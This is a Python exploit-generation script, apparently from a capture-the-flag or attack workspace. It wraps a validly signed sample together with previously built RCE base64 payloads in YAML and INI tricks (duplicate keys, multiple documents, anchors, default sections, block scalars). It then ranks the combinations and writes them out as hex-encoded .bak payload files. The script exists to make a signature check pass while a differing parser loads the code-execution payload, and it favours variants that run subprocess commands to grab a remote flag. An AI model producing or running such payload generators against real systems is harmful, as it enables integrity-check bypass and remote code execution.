#!/usr/bin/env python3
"""Build a compact queue for YAML/INI-style inner parser differentials."""
from __future__ import annotations

import binascii
import hashlib
import importlib.util
import json
import re
import sys
import time
from pathlib import Path
from typing import Any

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-yaml-ini-payloads"


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_b64_files() -> list[Path]:
    files: list[Path] = []
    for root_name in ("rce-gadget-output", "manual-minimal-gadget-output"):
        dirs = sorted((HERE / root_name).glob("*/remote_flag"))
        if dirs:
            files.extend(sorted(dirs[-1].glob("*.b64.txt")))
    if not files:
        raise SystemExit("no remote_flag b64 files found; run RCE gadget builders first")
    return files


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def sq(value: bytes) -> bytes:
    return b"'" + value + b"'"


def yaml_pair(payload_key: bytes, digest_key: bytes, b64_value: bytes, digest_value: bytes) -> bytes:
    return payload_key + b": " + sq(b64_value) + b"\n" + digest_key + b": " + sq(digest_value) + b"\n"


def yaml_inline(payload_key: bytes, digest_key: bytes, b64_value: bytes, digest_value: bytes) -> bytes:
    return b"{" + payload_key + b": " + sq(b64_value) + b", " + digest_key + b": " + sq(digest_value) + b"}"


def yaml_record(payload_key: bytes, digest_key: bytes, b64_value: bytes, digest_value: bytes) -> bytes:
    return b"  - " + payload_key + b": " + sq(b64_value) + b"\n    " + digest_key + b": " + sq(digest_value) + b"\n"


def yaml_block_record(name: bytes, inner: bytes) -> bytes:
    return name + b": |-\n  " + inner + b"\n"


def ini_pair(section: bytes, payload_key: bytes, digest_key: bytes, b64_value: bytes, digest_value: bytes) -> bytes:
    return b"[" + section + b"]\n" + payload_key + b"=" + b64_value + b"\n" + digest_key + b"=" + digest_value + b"\n"


def ini_duplicate_keys(payload_key: bytes, digest_key: bytes, first_b64: bytes, second_b64: bytes, digest: bytes) -> bytes:
    return (
        b"[save]\n"
        + payload_key
        + b"="
        + first_b64
        + b"\n"
        + digest_key
        + b"="
        + digest
        + b"\n"
        + payload_key
        + b"="
        + second_b64
        + b"\n"
    )


def score(rec: dict[str, Any]) -> int:
    variant = str(rec.get("rce_variant", ""))
    grammar = str(rec.get("grammar", ""))
    pattern = str(rec.get("pattern", ""))
    value = 0
    if "subprocess_getoutput" in variant:
        value += 180
    if "flagonly" in variant:
        value += 120
    if "noeval" in variant:
        value += 90
    if "manual_noeval" in variant:
        value += 90
    if variant.startswith("p0_"):
        value += 70
    if "_state" in variant:
        value += 35
    if grammar == "yaml" and pattern in {"yaml_duplicate_valid_then_rce", "yaml_documents_valid_then_rce", "yaml_block_valid_then_rce"}:
        value += 70
    if grammar == "ini" and pattern in {"ini_duplicate_keys_valid_then_rce", "ini_duplicate_sections_valid_then_rce", "ini_current_next"}:
        value += 70
    if "rce_then_valid" in pattern:
        value += 35
    if "anchor" in pattern or "default" in pattern:
        value += 25
    value -= int(rec.get("body_len", 0)) // 600
    return value


def feature_keys(rec: dict[str, Any]) -> list[str]:
    variant = str(rec.get("rce_variant", ""))
    return [
        f"grammar:{rec.get('grammar')}",
        f"pattern:{rec.get('pattern')}",
        f"fieldset:{rec.get('fieldset')}",
        "style:subprocess_getoutput" if "subprocess_getoutput" in variant else "",
        "style:manual" if "manual_noeval" in variant else "",
        "style:p0" if variant.startswith("p0_") else "",
        "style:state" if "_state" in variant else "",
        "style:flagonly" if "flagonly" in variant else "",
    ]


def make_yaml_records(valid_b64: bytes, valid_digest: bytes, rce_b64: bytes) -> list[tuple[str, str, bytes]]:
    fieldsets = [
        ("save_digest", b"save", b"digest"),
        ("payload_sig", b"payload", b"sig"),
        ("data_hash", b"data", b"hash"),
    ]
    rows: list[tuple[str, str, bytes]] = []
    for fieldset, payload_key, digest_key in fieldsets:
        valid_pair = yaml_pair(payload_key, digest_key, valid_b64, valid_digest)
        rce_pair = yaml_pair(payload_key, digest_key, rce_b64, valid_digest)
        rows.extend(
            [
                ("yaml_duplicate_valid_then_rce", fieldset, valid_pair + rce_pair),
                ("yaml_duplicate_rce_then_valid", fieldset, rce_pair + valid_pair),
                ("yaml_documents_valid_then_rce", fieldset, b"---\n" + valid_pair + b"---\n" + rce_pair),
                ("yaml_documents_rce_then_valid", fieldset, b"---\n" + rce_pair + b"---\n" + valid_pair),
                ("yaml_records_valid_then_rce", fieldset, b"records:\n" + yaml_record(payload_key, digest_key, valid_b64, valid_digest) + yaml_record(payload_key, digest_key, rce_b64, valid_digest) + b"active: 1\n"),
                ("yaml_records_rce_then_valid", fieldset, b"records:\n" + yaml_record(payload_key, digest_key, rce_b64, valid_digest) + yaml_record(payload_key, digest_key, valid_b64, valid_digest) + b"active: 0\n"),
                (
                    "yaml_nested_active_next",
                    fieldset,
                    b"current: " + yaml_inline(payload_key, digest_key, valid_b64, valid_digest) + b"\nnext: " + yaml_inline(payload_key, digest_key, rce_b64, valid_digest) + b"\nactive: next\n",
                ),
                (
                    "yaml_nested_active_current",
                    fieldset,
                    b"next: " + yaml_inline(payload_key, digest_key, rce_b64, valid_digest) + b"\ncurrent: " + yaml_inline(payload_key, digest_key, valid_b64, valid_digest) + b"\nactive: current\n",
                ),
                (
                    "yaml_anchor_valid_alias_rce",
                    fieldset,
                    b"valid: &valid " + yaml_inline(payload_key, digest_key, valid_b64, valid_digest) + b"\nchosen: *valid\nrce: &rce " + yaml_inline(payload_key, digest_key, rce_b64, valid_digest) + b"\nchosen: *rce\n",
                ),
                (
                    "yaml_anchor_rce_alias_valid",
                    fieldset,
                    b"rce: &rce " + yaml_inline(payload_key, digest_key, rce_b64, valid_digest) + b"\nchosen: *rce\nvalid: &valid " + yaml_inline(payload_key, digest_key, valid_b64, valid_digest) + b"\nchosen: *valid\n",
                ),
            ]
        )
    rows.extend(
        [
            (
                "yaml_block_valid_then_rce",
                "inner",
                yaml_block_record(b"save", valid_b64 + valid_digest) + yaml_block_record(b"next", rce_b64 + valid_digest),
            ),
            (
                "yaml_block_rce_then_valid",
                "inner",
                yaml_block_record(b"save", rce_b64 + valid_digest) + yaml_block_record(b"next", valid_b64 + valid_digest),
            ),
        ]
    )
    return rows


def make_ini_records(valid_b64: bytes, valid_digest: bytes, rce_b64: bytes) -> list[tuple[str, str, bytes]]:
    fieldsets = [
        ("save_digest", b"save", b"digest"),
        ("payload_sig", b"payload", b"sig"),
        ("data_hash", b"data", b"hash"),
    ]
    rows: list[tuple[str, str, bytes]] = []
    for fieldset, payload_key, digest_key in fieldsets:
        valid_section = ini_pair(b"save", payload_key, digest_key, valid_b64, valid_digest)
        rce_section = ini_pair(b"save", payload_key, digest_key, rce_b64, valid_digest)
        rows.extend(
            [
                ("ini_duplicate_keys_valid_then_rce", fieldset, ini_duplicate_keys(payload_key, digest_key, valid_b64, rce_b64, valid_digest)),
                ("ini_duplicate_keys_rce_then_valid", fieldset, ini_duplicate_keys(payload_key, digest_key, rce_b64, valid_b64, valid_digest)),
                ("ini_duplicate_sections_valid_then_rce", fieldset, valid_section + rce_section),
                ("ini_duplicate_sections_rce_then_valid", fieldset, rce_section + valid_section),
                (
                    "ini_current_next",
                    fieldset,
                    ini_pair(b"current", payload_key, digest_key, valid_b64, valid_digest)
                    + ini_pair(b"next", payload_key, digest_key, rce_b64, valid_digest)
                    + b"[meta]\nactive=next\n",
                ),
                (
                    "ini_next_current",
                    fieldset,
                    ini_pair(b"next", payload_key, digest_key, rce_b64, valid_digest)
                    + ini_pair(b"current", payload_key, digest_key, valid_b64, valid_digest)
                    + b"[meta]\nactive=current\n",
                ),
                (
                    "ini_default_override_rce",
                    fieldset,
                    b"[DEFAULT]\n" + payload_key + b"=" + valid_b64 + b"\n" + digest_key + b"=" + valid_digest + b"\n[save]\n" + payload_key + b"=" + rce_b64 + b"\n",
                ),
                (
                    "ini_default_override_valid",
                    fieldset,
                    b"[DEFAULT]\n" + payload_key + b"=" + rce_b64 + b"\n" + digest_key + b"=" + valid_digest + b"\n[save]\n" + payload_key + b"=" + valid_b64 + b"\n",
                ),
            ]
        )
    rows.extend(
        [
            ("ini_inner_duplicate_valid_then_rce", "inner", b"[save]\ninner=" + valid_b64 + valid_digest + b"\ninner=" + rce_b64 + valid_digest + b"\n"),
            ("ini_inner_duplicate_rce_then_valid", "inner", b"[save]\ninner=" + rce_b64 + valid_digest + b"\ninner=" + valid_b64 + valid_digest + b"\n"),
        ]
    )
    return rows


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")

    candidates: list[dict[str, Any]] = []
    for variant_path in latest_b64_files():
        variant_name = variant_path.stem.replace(".b64", "")
        rce_b64 = variant_path.read_bytes().strip()
        for grammar, maker in (("yaml", make_yaml_records), ("ini", make_ini_records)):
            for pattern_name, fieldset, inner in maker(valid_b64, valid_digest, rce_b64):
                body = outer_hex(inner)
                candidates.append(
                    {
                        "label": safe(f"{len(candidates):05d}_{grammar}_{pattern_name}_{fieldset}_{variant_name}.bak"),
                        "body": body,
                        "loader_target": "rce_inner_yaml_ini",
                        "rce_variant": variant_name,
                        "grammar": grammar,
                        "pattern": pattern_name,
                        "fieldset": fieldset,
                        "inner_len": len(inner),
                        "body_len": len(body),
                        "body_sha256": hashlib.sha256(body).hexdigest(),
                        "note": "valid signed sample and RCE base64 are encoded as YAML/INI duplicate keys, document streams, sections, anchors, or block scalars",
                    }
                )

    candidates.sort(key=lambda rec: (-score(rec), rec["body_len"], rec["label"]))
    selected: list[dict[str, Any]] = []
    covered = set()
    selected_hashes = set()
    required = {key for rec in candidates for key in feature_keys(rec) if key}
    for rec in candidates:
        rec_hash = rec["body_sha256"]
        if rec_hash in selected_hashes:
            continue
        gain = len({key for key in feature_keys(rec) if key and key not in covered})
        if gain or len(selected) < 64:
            selected.append(rec)
            selected_hashes.add(rec_hash)
            covered.update(key for key in feature_keys(rec) if key)
        if len(selected) >= 96 and covered >= required:
            break
    for rec in candidates:
        if len(selected) >= 96:
            break
        if rec["body_sha256"] in selected_hashes:
            continue
        selected.append(rec)
        selected_hashes.add(rec["body_sha256"])

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    manifest_rows = []
    for idx, rec in enumerate(selected, 1):
        dst = payload_dir / rec["label"]
        dst.write_bytes(rec.pop("body"))
        rec["selected_file"] = str(dst.relative_to(HERE))
        rec["inner_yaml_ini_rank"] = idx
        rec["inner_yaml_ini_score"] = score(rec)
        manifest_rows.append(rec)

    counts: dict[str, dict[str, int]] = {"grammars": {}, "patterns": {}, "fieldsets": {}, "variants": {}}
    for rec in manifest_rows:
        for bucket, key in (
            ("grammars", str(rec.get("grammar"))),
            ("patterns", str(rec.get("pattern"))),
            ("fieldsets", str(rec.get("fieldset"))),
            ("variants", str(rec.get("rce_variant"))),
        ):
            counts[bucket][key] = counts[bucket].get(key, 0) + 1

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "candidate_count": len(candidates),
        "selected_count": len(manifest_rows),
        "coverage_feature_count": len(covered),
        "required_feature_count": len(required),
        "counts": counts,
        "selected": manifest_rows,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if manifest_rows else 1


if __name__ == "__main__":
    raise SystemExit(main())
